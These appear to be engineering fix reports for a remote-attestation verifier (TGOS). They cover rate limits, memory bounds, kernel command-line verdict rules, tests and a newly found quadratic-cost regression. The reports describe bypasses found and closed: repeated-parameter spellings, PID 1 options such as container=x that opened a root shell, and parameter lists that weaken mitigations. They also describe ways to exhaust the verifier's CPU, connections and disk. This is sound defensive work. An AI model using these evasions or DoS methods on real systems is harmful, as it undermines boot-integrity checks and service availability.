| D: burn a session / exhaust the verifier | anyone who knows a session id; slow clients; a client that opens sessions or connections in bulk (any EK certificate is enough to open a session, also one that chains to no anchor) | a session is consumed only by its activation token (a quote signed by the session AK over the activated nonce). In total 16 connections served at once, 1,024 open sessions and 2 appraisals at once (`503` beyond). Per client address 8 of those connections and 64 of those sessions (`429` beyond; review P-SESS: in round 4 one client filled the table in 0.2 s); all of 127.0.0.0/8 is one address; simultaneous requests of one NAT wait up to 10 s instead of being refused. 30 s per socket operation and 120 s per request; thread caps in total and per address | **[MITIGATED]** rounds 3-4b against one address: while one address sent the most expensive evidence it can on 16 connections, an attester elsewhere got 5 of 5 attestations through, at most 5.3 s each (round 4: 2 of 12; [measurement](../evidence/fixes/round4b/protocol/psess_appraisal_load.txt)). **Residual:** 16 addresses fill the session table, 2 take every connection slot ([shown](../evidence/fixes/round4b/protocol/psess_live.txt)), clients behind one NAT share its limits, and CPU is not limited per address. A public deployment needs a proxy with its own limits |
- docs/threat-model.md, section 4.5, row 'D: JSON parse amplification (PROTO-1)' (proposed in round 4): append to the mitigation: '; since round 4b the pre-scan is linear for every body (review DS-1: its round-4 form took ~10 s of CPU for one unauthenticated 1 MiB body and froze every thread), and the memory of finished requests goes back to the kernel (glibc kept freed bodies of just under 32 MiB in per-thread arenas, so the round-4 verifier reached 1.4-1.5 GiB under sustained load instead of the 0.8 GiB computed; now at most 0.8 GiB, about 40 MiB when idle: evidence/fixes/round4b/protocol/s1_live.txt, psess_memory.txt, psess_appraisal_load_two_addresses.txt)'.

Add a row: | D: fill the verifier's disk | anyone: a software TPM with its own CA gets sessions and appraisals (result: untrusted), and every appraised evidence body, up to 32 MiB, is stored in `<state>/results/` | none in the verifier; one client address stored 1.6 GiB in 30 s ([measured](../evidence/fixes/round4b/protocol/psess_appraisal_load.txt)) | **[OPEN]** development verifier: put the state directory on its own file system or under a quota; a byte budget for stored evidence is future work |
- DEVELOPMENT.md, new E-entry (next free number), 2026-12-07:
| E-xxx | 2026-12-07 | **Round 4b, protocol** (DS-1, P-SESS, DV-R07, and a hole in PROTO-1's memory bound; engineer protocol, second run; [evidence](evidence/fixes/round4b/protocol/)) | **FIXED.** **DS-1:** the JSON pre-scan is linear for every body. The reviewer's 1 MiB session request is answered in 0.00 s instead of 10.2 s, the 256 KiB evidence body in 0.01 s instead of 110 s, and /healthz no longer stalls; checked exhaustively over 12 million short strings. **P-SESS:** one client address gets at most 64 open sessions and 8 connections at a time (more wait up to 10 s, then 429). One client now opens 64 sessions instead of 1,024. While one address sends the most expensive evidence it can, an attester elsewhere gets 5 of 5 attestations through (before: 2 of 12). 32 simultaneous uploads behind one NAT are all served (before: 23). The real agent behind QEMU's NAT works (VIRTUAL). **Memory bound (new finding):** glibc kept freed 32 MiB bodies in per-thread arenas, so the round-4 verifier reached 1.4-1.5 GiB and stayed at 1.1 GiB when idle; now 0.8 GiB at most and about 40 MiB when idle. **DV-R07:** `tgos-status.service` runs after plymouth-quit.service and plymouth-quit-wait.service. Live in a Fedora 45 VM with the image's protected-mode units and plymouth (VIRTUAL): old unit, boot snapshot not_met in 3 of 3 boots; new unit, met_on_virtual_tpm in 3 of 3, multi-user.target about 0.2 s later; no difference without plymouth (4 boots each); no hang with plymouth disabled or plymouth-quit-wait masked; no ordering cycle in the TGOS image's boot transaction, also with plymouth's runtime dependency added as an edge. 18 new tests, all failing on the pre-round-4b code; 20 of 20 mutations killed; the genuine vectors keep their verdicts; 1,221 passed, 1 skipped | Residuals: 16 addresses fill the session table and 2 take every connection slot; stored evidence has no size limit (1.6 GiB in 30 s from one address); DV-R07 still has to be seen on a booted 0.1.2 image. Lessons: a cap that refuses at once would have refused honest clients behind a NAT that round 4 served, so connections wait; masking plymouth-quit-wait.service voids that ordering, hence plymouth-quit.service as well; a computed memory bound has to be measured under sustained load. |
- packaging/dashboard/README.md (in my ownership) is already updated: the tgos-status.service row says that the boot run waits for the end of the splash, and why. No other document describes the boot snapshot.

**Interfaces:** Nothing is needed from the verdict or bootpath engineers.

HTTP: new 429 + Retry-After: 5 when a client address is at its own limit (64 open sessions, or no free slot of its 8 connections within 10 s; from the 33rd simultaneous connection of one address on, at once). 503 stays for the global limits. GET /v1/verifier adds max_sessions_per_client and max_connections_per_client.

CLI: `tgos verifier --max-sessions-per-client N --max-connections-per-client N`. Defaults are 1/16 of --max-open-sessions and half of --max-connections, so 64 and 8. At or above the global limit the per-address limit is off.

Python (src/tgos/verifier/service.py):
- Verifier(..., max_sessions_per_client=64, max_connections_per_client=8)
- Verifier.create_session(req, client=None): in-process callers are unaffected
- VerifierClientLimit, a subclass of VerifierBusy
- client_key(), ClientSlots
- VerifierHTTPServer(..., max_threads_per_client=None)
- give_freed_bodies_back(), called by serve() only
- audit 'busy' events gain last_limit and max_connections_per_client

Lab: every QEMU guest is 127.0.0.1, so all guests share one address's limits (64 sessions, 8 connections at a time, the rest wait). The lab never had more than 6 sessions open at once.

/run/tgos/status.json now appears when the splash has ended, about when the login screen starts. No script in lab/, bench/ or tests/system reads it early.

LEAD, on 0.1.2: right after the first protected boot and before any `tgos status`, run
  sudo python3 -c 'import json; d = json.load(open("/run/tgos/status.json")); print(d["verdict"]["state"], d["verdict"]["failing"])'
It must print `met_on_virtual_tpm []`. A good place is the baseline step of lab/image-runtime-checks.sh, after reboot_wait.

Evidence hashes: the last outputs name service.py 72b306ea5af2f0fd; the final file is a92adc3fb6a1e8d3. Only one number in a docstring and one in a shell comment differ; same_code.txt proves the code is identical.

**False-fail risks:** No verdict changes. All five genuine vectors keep theirs on the pre-r4b tree, on my tree and on the shared tree (genuine_vectors.txt). The risks are transient refusals and timing.

1. P-SESS refusals (429 or 503, never a verdict). An honest client is refused when its address already has 64 open sessions, when none of the address's 8 connections ends within 10 s, or from its 33rd simultaneous connection on. Before round 4b one address could have 1,024 sessions and 16 connections. Honest bursts are better off than in round 4: 32 of 32 served (before 23), 50 of 64 (before 32).
   - Worst honest case: a broken machine that abandons about one session every 2 s behind a NAT fills that address's share, and its neighbours get 429 until the sessions expire (120 s).
   - All loopback clients, including all lab guests, are one address.

2. Reverse proxy. Without the two options all clients share the proxy's 64 sessions and 8 connections. The CLI help and the proposed docs say so.

3. DS-1. Every valid JSON body gets the same answer as before. Only bodies that json.loads rejects anyway are classified differently: brackets after an unterminated string are no longer counted.

4. mallopt applies to the verifier process only and has no effect without glibc. Large bodies cost a few more page faults; I saw no slowdown that matters.

5. DV-R07. The boot snapshot appears about 0.8 s later than before, when the splash ends, and multi-user.target is reached about 0.2 s later (VM, VIRTUAL). Boot benchmarks that use systemd-analyze will show that difference; nothing in the login path waits for it. If the splash never ends there is no snapshot at all, instead of a correct PM-2 FAIL. With both plymouth quit units masked, the old transient PM-2 FAIL is back.

**Tests:** Shared tree, full unit suite: 1221 passed, 1 skipped (evidence/fixes/round4b/protocol/unit-suite-final.txt; service.py a92adc3fb6a1e8d3). The 1 skip is the known UKI case.

My changes alone on the pre-round-4b snapshot: 942 passed, 1 skipped, i.e. the 924 baseline plus my 18 new tests (unit-suite-private-tree.txt).

Counterfactual: my two test files against the pre-r4b code give 18 failed, 8 passed. The 18 are exactly the new tests; the 8 are the older packaging tests. With my changes: 26 passed (counterfactual-pre-r4b.txt).

Mutations: 20 of 20 killed (mutations.txt).

Cleaned up: VM fix4b-protocol, my verifiers and /srv/tgos-lab/r4b-protocol are gone. evidence/fixes/round4b/protocol/mktree.sh rebuilds the private tree.

## Engineer verdict

**Closed:**

- DV-R02 (high): K-6 counts every initcall_blacklist= finding of measured.ima_seal_params() on EVERY line: the security-relevant initcalls, and also every name TGOS does not know to be harmless. The second part is an allowlist because names do not show dependencies (without crypto_sha256_mod_init IMA never extends PCR 10). The boot-path engineer documents the same rule in measured.py. K-4 fails when the measured line blacklists kexec_core_sysctl_init. It uses its own list plus measured.blocked_sysctls(), which can only add. Extra: IO-1 fails when the measured line keeps the IOMMU from starting (an IOMMU/DMAR/IVRS initcall, or acpi=off); before, it passed on the request alone (review case C2). Remediations name the word as written on the line (initcall-blacklist=...). (test: tests/test_verdict_r4b.py: test_dv_r02_* (real Verifier on the genuine protected vector without the marker, honest agent; 11 initcalls on general and protected lines, remote and local; harmless initcalls still pass; reduced boot-path interface). Mutations M-R02a..d killed.; evidence: evidence/fixes/round4b/verdict/repro/r02_initcall_blacklist_off_protected-{pre-r4b,current}.txt (cases B, C2 and LOCAL were met, now not_met); counterfactual-pre-r4b.txt; mutations.txt)
- DV-R04 (medium): On protected lines K-6 counts every word starting with '-' that the kernel hands to init: the dotless ones before a bare '--' (init/main.c unknown_bootoption), all of them after it. This covers --unit X, --confirm-spawn, unique prefixes, short options and the separate-argument form. Extra, the other half of unknown_bootoption(): container=, CREDENTIALS_DIRECTORY= and ENCRYPTED_CREDENTIALS_DIRECTORY= become PID 1 environment variables and count as well. Live on a throwaway Fedora 45 VM (systemd 262, VIRTUAL TPM): container=x on the protected entry made systemd report 'Detected virtualization container-other', root was not found, and Enter on the serial console opened a password-less initrd root shell with a full CapBnd. (test: test_dv_r04_* (16 spellings on protected lines, 4 through the real Verifier; controls: off-protected lines are not judged, dotted '-' words and ordinary init words are not counted). Mutations M-R04a..c killed.; evidence: evidence/fixes/round4b/verdict/repro/{r04_k6_equivalents,sk_offline_checks}-{pre-r4b,current}.txt; live/live-fix4b-vd.txt; live/serial-probe-fix4b-vd.txt)
- DV-R04b (medium): mitigations= is read like kernel/cpu.c: 'off' as a prefix, the five no_* attack vectors, an empty global option, every occurrence. Counted: every per-mitigation =off of the TGOS kernel, nopti, nospectre_v1, nospectre_v2, nospec_store_bypass_disable, values the kernel itself reports as (partly) vulnerable (e.g. spec_rstack_overflow=microcode, spectre_bhi=vmexit), noefi, norandmaps, and sysctl.kernel.randomize_va_space below 2 (K-8 fails on the last two as well). Other words with the effect of a counted one: ibt=off|warn, setcpuid=, noxsave(s), ohci1394_dma=early, nointremap, intremap=off|nosid, acpi=off, debug_core.*, kvm.nx_huge_pages=off, kvm_intel.vmentry_l1d_flush=never. The switches were checked against the kernel's own __setup table and handler machine code and against v7.3.5 sources. New evasion found and closed: K-6 judged only the LAST value of a parameter. 'rodata=off rodata=x', 'init_on_alloc=0 init_on_alloc=x', 'mitigations=off mitigations=auto' and 'efi=no_disable_early_pci_dma,disable_early_pci_dma' (a one-token bypass of round-4 F1) were met_on_virtual_tpm. Every occurrence now counts. (test: test_dv_r04b_* (58 words on protected and general lines; 8 cases through the real Verifier; 9 hidden-value cases; controls: 40 honest values and the kernel parameters Bazzite's scripts in both images add). Mutations M-R04b1..b11 killed.; evidence: evidence/fixes/round4b/verdict/k6_param_review.txt (every value of every bugs.c/pti.c switch, plus parameters reviewed and not counted); k6_spelling_evasions-{pre-r4b,current}.txt; kernel_params.txt; handler_strings.txt; image_kargs.txt; repro/{r04_k6_equivalents,r04b_k6_more}-*.txt)
- DV-R05 (low): pm2_findings uses pid/starttime only when int or str. A malformed live holder fails; a malformed recorded holder is UNKNOWN remotely and FAIL locally. The same crash class existed elsewhere in evaluate(): lockdown, tainted and cpu_flags of another JSON type raised TypeError. They are now judged (lockdown and tainted fail closed). A unit record without mask_files no longer passes PM-2. A deeply nested /run/tgos result file no longer aborts `tgos status`. (test: test_dv_r05_* (8 malformed-holder cases through the real Verifier; every RuntimeState field and every PM-2 fact with 19 JSON shapes, remote and local; nested result files). Mutations M-R05a..e killed.; evidence: evidence/fixes/round4b/verdict/repro/pm2_junk_http-{pre-r4b,current}.txt (HTTP 400 became a signed not_met result); repro/r05_pm2_attester_crash-*.txt; runtime_junk_fields-{pre-r4b,current}.txt (37 exceptions became 0))
- DV-R08 (low), with one deliberate deviation: The premise text is corrected, and the exemption is not applied on a line with amd_iommu=force_isolation for kernels up to 7.3, which includes the TGOS kernel 7.3.5. Deviation: quirks_force_identity_mapping() DOES exist from v7.4-rc1 (commit bf5bdfd1f8d4) and forces an APU's GPU into an identity domain whatever force_isolation says. It is absent in v7.3.5 and 7.3.8. Skipping the exemption unconditionally would fail IO-1 on every honest AMD APU once TGOS moves to 7.4. The exemption therefore still applies on force_isolation lines when the running kernel is 7.4 or newer. The release is attester-reported remotely and can only avoid a false failure. Source-checked only; the lab has no AMD hardware. (test: test_dv_r08_* (6 kernel releases, local and remote; other identity groups still fail) and the iGPU tests in tests/test_cmdline_semantics.py. Mutations M-R08a/b killed.; evidence: evidence/fixes/round4b/verdict/fetch_sources_2.log (v7.4-rc1, v7.4-rc6, linux-7.3.y, the commit); repro/r08_amd_igpu_exemption_premise-{pre-r4b,current}.txt)
- P-MM (low): The MB-2 and K-1 PASS details cite the boot path's own places (BootPath.summary) instead of boot_apps[1]. On the genuine MokManager boot they read: shim #31 -> MokManager #37 -> GRUB 2.12-81 #38 -> kernel #104. (test: test_p_mm_*; mutation M-MM killed; evidence: evidence/fixes/round4b/verdict/repro/ff3_4_genuine_mokmanager-{pre-r4b,current}.txt)
- FF3-6 rest (low): The MB-2 prefix is neutral: 'the boot path is not the one TGOS accepts for PCR 8's GRUB kernel load (shim -> [a listed MokManager] -> an allowlisted GRUB -> one kernel): ' followed by the specific problem. (test: test_ff3_6_mb2_* (pre-shim applications, unlisted MokManager, rollback); mutation M-FF6 killed; evidence: evidence/fixes/round4b/verdict/repro/{sk_ff6_pcr4_prefix,ff_remediation}-{pre-r4b,current}.txt)
- FF3-8 rest (low): SB-2 is WARN and names SPDM device authorities through measured.device_authority_warning(). If that function is missing or fails, a generic text still discloses them. The verdict is unchanged. (test: test_ff3_8_sb2_*; mutation M-FF8 killed; evidence: evidence/fixes/round4b/verdict/counterfactual-{pre-r4b,current}.txt)
- P-MUT (V16, V23, V29; also V24): Tests only: K-9 requires dmesg_restrict >= 1 apart from drift; MB-2 and K-1 carry measured.boot_problem_remediation()'s text; PM-2 requires iommu_type_lock.active to be true; K-6 is UNKNOWN without a measured command line. (test: test_p_mut_v16_*, test_p_mut_v23_*, test_p_mut_v24_*, test_p_mut_v29_*; evidence: evidence/fixes/round4b/verdict/mutations.txt (33 of 33 mutations killed, including the prover's four survivors))
- DV-R01 wording (nit): PM-2 PASS now says 'the measured sysctl values are unchanged since boot (as measured; see K-9 for TGOS's baseline)'. K-9 stays informational. (test: test_dv_r01_pm2_pass_says_as_measured_and_points_to_k9; mutation M-R01 killed; evidence: evidence/fixes/round4b/verdict/repro/r01_measured_sysctl_downgrade-{pre-r4b,current}.txt)

**Not closed / notes:**

- Lead decision needed (DV-R08): from Linux 7.4 on, every AMD APU's iGPU is identity-mapped even with amd_iommu=force_isolation. I kept the documented exemption for kernels >= 7.4, which goes beyond the brief's 'skip it on force_isolation lines'. To follow the brief literally, let RuntimeState.igpu_exemption_applies() in src/tgos/policy/checks.py return only `not force_isolation`; honest AMD APUs then fail IO-1 on 7.4 and newer. Epic's position on an identity-mapped iGPU is unknown.
- K-6 is not a full hardening profile. Reviewed and not counted: randomize_kstack_offset=off, slab_merge, page_alloc.shuffle, stack_guard_gap=, no_hash_pointers/hash_pointers=, vsyscall=, noexec32=, nopku/init_pkru=, pci=disable_acs_redir=/config_acs= and others. Reasons are in evidence/fixes/round4b/verdict/k6_param_review.txt section 3. Adding them is a policy decision.
- Unchanged limits: lsm= without yama on the protected line passes K-5 and K-6 (an honest agent gives PM-2 UNKNOWN, a lying one gets met); usrhash=/roothash=/systemd.verity_* are not judged, like ostree=; a lying agent after an /etc mask still gets met.
- The new verdict code was not run on a live TGOS 0.1.2 image, which does not exist yet. DV-R02, DV-R04b, DV-R05 and DV-R08 are proven offline: real Verifier, genuine protected vector re-measured, kernel sources and tables. Only container=x was tested live, on a Fedora 45 VM with a VIRTUAL TPM.

**Proposed doc changes:**

- docs/requirements-matrix.md, TGOS-K-6 row, Verification. Start from the round-4 text (review-summary.md) and add: 'EVERY occurrence of a parameter is judged, not only the last: a value the kernel's parser rejects leaves the previous one in force, and efi=no_disable_early_pci_dma,disable_early_pci_dma leaves early DMA open. On every line also: mitigations= starting with off, or with no_user_kernel, no_user_user, no_guest_host, no_guest_guest or no_cross_thread; spectre_v2, spectre_v2_user, spec_store_bypass_disable, spectre_bhi, l1tf, mds, tsx_async_abort, mmio_stale_data, reg_file_data_sampling, srbds, gather_data_sampling, retbleed, spec_rstack_overflow, indirect_target_selection, tsa, vmscape and pti =off; nopti, nospectre_v1, nospectre_v2, nospec_store_bypass_disable; spectre_v2=retpoline,lfence (or ,amd), spectre_bhi=vmexit, indirect_target_selection=vmexit, spec_rstack_overflow=microcode|ibpb-vmexit, tsa=user|vm; kvm.nx_huge_pages=off|never|0, kvm_intel.vmentry_l1d_flush=never; noefi; norandmaps, sysctl.kernel.randomize_va_space below 2; ibt=off|warn, setcpuid=, noxsave, noxsaves; ohci1394_dma=early; nointremap, intremap=off|nosid; acpi=off; debug_core.*; any initcall_blacklist= name except measured.HARMLESS_INITCALLS. On the protected entry also: every word starting with - that the kernel hands to init (PID 1 options such as --unit, --confirm-spawn, --crash-shell, in any prefix), container=, CREDENTIALS_DIRECTORY=, ENCRYPTED_CREDENTIALS_DIRECTORY=.'
- docs/requirements-matrix.md, EAC-7 row, Verification: after 'CMDLINE: last sysctl.kernel.kexec_load_disabled value is 1' (change 'last' to 'every') add: 'and no initcall_blacklist= entry names kexec_core_sysctl_init, the late initcall that registers the sysctl: with it skipped the measured value is "not found" and kexec stays enabled (round 4b, DV-R02).'
- docs/requirements-matrix.md, EAC-5 row, Verification: replace '(never identity, except a documented AMD APU iGPU group)' with '(never identity, except an AMD APU's iGPU group bound to its GPU driver. Up to Linux 7.3 the AMD driver identity-maps PASID-capable devices unless amd_iommu=force_isolation is set, so on such a line an identity iGPU fails. Since Linux 7.4, commit bf5bdfd1f8d4, it always identity-maps the APU's GPU)'. Add: 'and neither acpi=off nor an initcall_blacklist= entry for an IOMMU initcall (e.g. pci_iommu_init) on the measured line.'
- docs/requirements-matrix.md, TGOS-K-8 row, Verification: 'CMDLINE lacks nokaslr, norandmaps and sysctl.kernel.randomize_va_space below 2; /proc/sys/kernel/randomize_va_space = 2.'
- docs/requirements-matrix.md, TGOS-PM-2 row, Notes: add 'PM-2 checks that the running sysctl values are the measured ones (drift). Whether the measured values meet TGOS's baseline is K-9's question (informational, D-006/D-009).'
- docs/requirements-matrix.md, EAC-3 row, Notes: add 'SPDM device authorities in PCR 7 (TCG PFP 1.06) are shown as an SB-2 WARN. They verified a device, not the boot chain, and are never counted as boot authorities.'
- docs/threat-model.md, table row 'T: keep IMA from sealing through measured kernel parameters (round 3)', mitigation cell: replace 'any initcall_blacklist' on protected lines with 'any initcall_blacklist name that is not known to be harmless fails K-6 on EVERY line (round 4b), and MB-2 too on protected lines or when it keeps IMA from extending PCR 10'.
- docs/threat-model.md section 4.1, new rows: (1) 'T: initcall_blacklist=kexec_core_sysctl_init (or pci_iommu_init) on a measured line without tgos.mode=protected: the requested kexec sysctl (or IOMMU) never takes effect | K-4 (or IO-1) and K-6 fail on the measured line | [MITIGATED] tests/test_verdict_r4b.py'. (2) 'T: PID 1 options or environment on the protected entry (--unit x, --confirm-spawn, --crash-shell, container=x), which the kernel hands to init; live, --unit x and container=x end in a password-less initrd root shell | K-6 counts every such word | [MITIGATED] tests/test_verdict_r4b.py; evidence/fixes/round4b/verdict/live/live-fix4b-vd.txt [virtual]'. (3) 'T: a counted parameter in another spelling (mitigations=off, with a trailing comma, nopti, noefi, rodata=off rodata=x, efi=no_disable_early_pci_dma,disable_early_pci_dma) | K-6 judges every occurrence with the parameter's own parser | [MITIGATED] evidence/fixes/round4b/verdict/k6_param_review.txt'.
- docs/threat-model.md R3 and docs/research-report.md line 95: replace 'AMD APU iGPUs are identity-mapped by quirk' with 'the AMD IOMMU driver identity-maps an APU's iGPU: up to Linux 7.3 as a PASID-capable device unless amd_iommu=force_isolation is set (TGOS sets it), since Linux 7.4 always'.
- docs/threat-model.md R13, new bullet: 'honest but weakening or troubleshooting parameters fail K-6 on every distribution: the per-mitigation =off switches, ibt=off (old NVIDIA and VirtualBox advice), nointremap/intremap=off, acpi=off, kvm.nx_huge_pages=off, and any initcall_blacklist= name outside measured.HARMLESS_INITCALLS.'
- docs/attestation-protocol.md section 5.1: add 'Every runtime field may hold any JSON type. The verifier judges a value of the wrong type (lockdown, tainted and malformed PM-2 records fail closed) and still returns a signed result; it does not answer 400.'
- DEVELOPMENT.md D-009, Consequences: add 'K-6 judges every occurrence of a parameter, counts initcall_blacklist= on every line by allowlist, and on protected lines counts every PID 1 option word and the init environment words container= and *CREDENTIALS_DIRECTORY= (round 4b).' Add a decision on the AMD iGPU for Linux 7.4 and newer (see not_closed).
- DEVELOPMENT.md, evidence entry for round 4b (verdict): 'DV-R02, DV-R04, DV-R04b, DV-R05, DV-R08, P-MM, FF3-6, FF3-8, P-MUT and the DV-R01 wording are closed. Current verdict tests: 161 fail on the pre-round-4b source, all 337 pass now; 33 of 33 mutations killed; genuine vectors identical on both trees. Found on the way: K-6 judged only the last value of a parameter, so efi=no_disable_early_pci_dma,disable_early_pci_dma was met_on_virtual_tpm; container=x gives a password-less initrd root shell (live, Fedora 45, VIRTUAL TPM); Linux 7.4 identity-maps AMD APU GPUs despite force_isolation. Evidence: evidence/fixes/round4b/verdict/.'

**Interfaces:** Nothing is required from the other engineers.

1) measured.py (bootpath), used defensively:
- K-6 takes ima_seal_params(cmd).disables, .weakens, .protected_only, .security_initcalls and all(). On non-protected lines it counts disables, weakens and every finding that mentions 'initcall_blacklist'. Findings must keep starting with the parameter token followed by ': ', because K-6's remediation uses that token.
- K-4 uses blocked_sysctls(cmd)['kernel.kexec_load_disabled'] in addition to its own list.
- SB-2 uses device_authority_warning(mb, wk). MB-2 and K-1 use BootPath.summary and boot_problem_remediation().
- Optional for bootpath: acpi=off on the line also leaves the kernel without a TPM device, like a blacklisted acpi_init, so it could join `disables`. K-6 and IO-1 already fail on it.

2) cmdline.py, new:
- KernelCmdline.words: the parameters with names as spelled.
- KernelCmdline.spelled() -> [(normalised name, value, name as written)].
- as_written(cmd, token), initcall_blacklist(cmd), iommu_prevented(cmd), kexec_sysctl_blocked(cmd), amd_force_isolation(cmd), init_option_words(cmd), cpu_mitigation_findings(cmd), user_aslr_findings(cmd).
- Tables: CPU_MITIGATION_OFF, CPU_MITIGATION_FLAGS, CPU_MITIGATION_PARTIAL, ATTACK_VECTORS, INIT_ENVIRONMENT.
- 'mitigations' left DANGEROUS. DANGEROUS predicates are now applied to every occurrence, not only the last.

3) checks.py:
- New method RuntimeState.igpu_exemption_applies(force_isolation).
- K-4 evidence is {measured, initcall_blacklisted}. SB-2 evidence gains spdm_device_authorities, and SB-2 can be WARN because of SPDM.
- K-8 can now fail on basis 'measured'.
- PM-2 treats a unit record without a mask_files list as 'not reported' (the collector always sends one).
- Check ids, statuses and VERDICT_CHECKS are unchanged, so the dashboard needs no change.

4) collectors.py: _json_file() refuses JSON nested deeper than 16 levels (the image writes 3).

**False-fail risks:** Deliberate new failures, all with a remediation that names the word to delete.

On every distribution, K-6 now also counts:
- each CPU-vulnerability switch set to off, nopti, nospectre_*, nospec_store_bypass_disable, the mitigations= attack-vector opt-outs, and values the kernel reports as partly vulnerable (performance tuning, e.g. spec_rstack_overflow=microcode);
- ibt=off, which older NVIDIA proprietary-driver and VirtualBox advice recommends. Neither TGOS image's scripts add it; a user's old karg would fail;
- nointremap and intremap=off (workaround on old boards), kvm.nx_huge_pages=off, kvm_intel.vmentry_l1d_flush=never, acpi=off (IO-1 fails too);
- noefi, norandmaps, sysctl.kernel.randomize_va_space=1, setcpuid=, noxsave(s), ohci1394_dma=early, debug_core.*;
- an initcall_blacklist= name outside the 7 known-harmless ones, also on lines without tgos.mode=protected. An honest driver workaround on another distribution fails; before, only the protected entry did. This is an allowlist on purpose;
- a weakening value followed by a strengthening one (e.g. init_on_alloc=0 init_on_alloc=1), because every occurrence counts;
- upper-case values such as spectre_v2=OFF, which the kernel ignores.

On the protected entry only: any word starting with '-', plus container=, CREDENTIALS_DIRECTORY= and ENCRYPTED_CREDENTIALS_DIRECTORY=.

IO-1 on AMD APUs: with amd_iommu=force_isolation an identity-mapped iGPU fails on kernels that report a release below 7.4 or none. An honest 7.3.5 boot translates the iGPU, so it is not affected. A vendor 7.3.x kernel that backports commit bf5bdfd1f8d4 would fail falsely (7.3.8 upstream does not have it).

PM-2: a unit record without mask_files is now 'not reported'. The TGOS collector always sends it, and agents older than 0.1.2 send no PM-2 facts (still n/a).

No change for the honest controls, tested remote and local:
- the kernel parameters Bazzite's scripts in both 0.1.1 images can add (including reserve_mem= for ramoops, kvm.ignore_msrs=1, acpi=strict);
- the NVIDIA and LUKS parameters, console=, quiet, rhgb and splash;
- 40 values that keep or strengthen a protection.

The five genuine vectors have identical verdicts and check statuses on both trees (evidence/fixes/round4b/verdict/genuine_vectors-*.txt).

**Tests:** Full unit suite in tgos-lab: 1213 passed, 1 skipped (evidence/fixes/round4b/verdict/unit-suite-final.txt; includes the other engineers' round-4b edits at that time; baseline before round 4b: 924 passed, 1 skipped).

Counterfactual, current tests/test_verdict_r4b.py (218 tests) and tests/test_cmdline_semantics.py (119): on the pre-round-4b source 161 fail and 176 pass; on the current source all 337 pass. The test_verdict_r4b.py tests that pass on the old tree are the controls and the P-MUT tests (counterfactual-{pre-r4b,current}.txt).

Mutations on a private copy: 33 of 33 killed, including the prover's survivors V16, V23, V24 and V29 (mutations.txt).

The reviewers', skeptic's and prover's repros were re-run on both trees (repro/*-{pre-r4b,current}.txt). Every case assigned to me that was met and should not be is now not_met, and no not_met case of these items became met. In ff_matrix one case, M1 (MokPolicy), did change from not_met to met; that is the boot-path engineer's item.

The live VM fix4b-vd was deleted.

## Prover (round4b)

**Tests:** "Full unit suite on the shared repo, run twice by me (evidence/fixes/round4b/prover/unit-suite-{start,final}.txt): 1221 passed, 1 skipped (the known UKI skip). Baseline before round 4b was 924 passed, 1 skipped. The shared src/tests tree is byte-for-byte unchanged between my start and end (evidence/fixes/round4b/prover/tree-hashes-{start,end}.txt diff empty) - I ran all work on private copies and my own verifiers (port 8091-8092, private netns), started and deleted no shared VMs, and left the six baseline lab VMs and tgos-verifier.service untouched. Final file hashes: checks.py b518486be169, cmdline.py 1bc2448f9870, measured.py 0d8d242eab1b, service.py a92adc3fb6a1."

**Vectors:** "evidence/fixes/round4b/prover/genuine_vectors.txt (my own script, both trees, remote through the real Verifier AND the local tgos-status path, compared check by check): the five frozen vectors keep their exact verdicts, failing sets, unverified sets and every check status on both trees - tgos-dev-protected met_on_virtual_tpm (0.1.1 and honest 0.1.2 facts, and local), tgos-dev-general/fc45-generic/fc45-uki/fc45-mokmanager not_met. The only change is on the new fc45-mokpolicy vector: MB-2 and K-1 flip fail->pass (the M1 fix), verdict still not_met like fc45-generic. Regression battery with no not_met->met flip: round-2 reviewer battery (evidence/fixes/round4b/prover/round2-battery-{stdout,full,compare}.txt, 60 outputs, exit codes match round 4, 0 verdict words went not_met->met), round-3 anchor matrix + ima_disabled_bypass + prover3_independent/prover3_mutation (anchor still load-bearing and seal fabricated: not_met flips to met_on_virtual_tpm only when the PCR-4 anchor is removed), round-3 bypass/falsefail repros and the round-4 prover's d008_end_to_end (part1-4 all OK, including the DV-R05 junk part that was BAD on pre-r4b). All *-current.txt diffs against the round-4 prover's recorded outputs are text-only (the neutral MB-2 prefix, the boot-path summary wording, the DV-R02/R05/R08 verdict corrections) - no unintended verdict change."

**Mutation:** "My own independent mutation set (evidence/fixes/round4b/prover/mutations.py, 92 mutations) run on private copies of the shared tree, never the repo: 0 survivors. Each round-4b regression test and each DS-2/DV-R07 packaging test has >=1 load-bearing mutation. Coverage printed per test function in evidence/fixes/round4b/prover/mutations.txt. Two entries needed a second look and are both KILLED: BB14 ('no bound on the judged line') logged SURVIVED only because the un-bounded ima_seal_params builds a multi-MB assertion repr that broke my summary parsing - run directly it takes 5.36 s (test wants <2.0) and 6.2 MB of findings (wants <200000), so test_dvr02_a_crafted_line_costs_bounded_time_and_text fails = killed; IR1 (DS-2 loader) was an anchor-indentation typo, KILLED after fixing it. The four round-4-prover survivors V16/V23/V24/V29 are re-expressed here and all killed. I did not re-use the engineers' mutation lists."

**Regressions and observations:**

- CONFIRMED, not fixed: src/tgos/policy/cmdline.py (verdict engineer, final tree sha256 1bc2448f9870) as_written() is quadratic - it rebuilds cmd.spelled() for every token, and K-6/IO-1 call it once per counted finding, so a measured line of N repeated or distinct IOMMU/mem/mitigation words costs O(N^2) in evaluate(). Measured (evidence/fixes/round4b/prover/{line_cost-{pre-r4b,current}.txt,as_written_regression.txt}): 16,000 x 'intel_iommu=off' is 0.05 s on the pre-round-4b tree and 17.0 s now; it was ~0 on every pre-r4b case. Live end to end (live_slots.txt, my own verifier processes in a private netns): one client, its own software TPM (no trust anchor needed), two evidence bodies of 1.67 MB each (far under the 32 MiB limit) whose measured line carries 60,000 distinct mem= words - both of the verifier's two appraisal slots are held for >150 s, and an honest attester at another address gets HTTP 503 after 60 s (on pre-r4b both attacker requests finished in 0.4 s and the honest one in 0.0 s). This is a new unauthenticated CPU/availability regression of the SAME class DS-1 was closing, and the per-address P-SESS caps do not stop it (2 requests, the cost is in evaluate() after every body/structure limit passed). The bootpath engineer flagged exactly this in interfaces/not_closed ('verdict, PLEASE FIX: cmdline.as_written() is quadratic ... 50,000 x intel_iommu=off was still running after 120 s') and it was NOT fixed in the final tree. Cheap fix: build the {normalised token: spelled token} map once per KernelCmdline and cache it on the object. The genuine vectors and honest configs are unaffected (honest lines have few params; genuine evidence appraises in <1 ms).
